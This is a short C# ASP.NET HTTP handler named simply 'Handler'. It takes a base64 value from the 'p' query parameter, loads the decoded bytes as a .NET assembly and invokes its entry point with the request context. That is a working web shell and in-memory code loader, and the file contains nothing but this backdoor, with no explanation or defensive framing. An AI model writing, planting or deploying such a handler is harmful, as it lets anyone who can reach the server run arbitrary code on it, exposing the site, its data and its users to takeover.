using System;
using System.Reflection;
using System.Web;
public class Handler : IHttpHandler {
    public bool IsReusable { get { return false; } }
    public void ProcessRequest(HttpContext context) {
        string p = context.Request.QueryString["p"];
        byte[] raw = Convert.FromBase64String(p);
        Assembly asm = Assembly.Load(raw);
        asm.EntryPoint.Invoke(null, new object[] { new object[] { context } });
    }
}
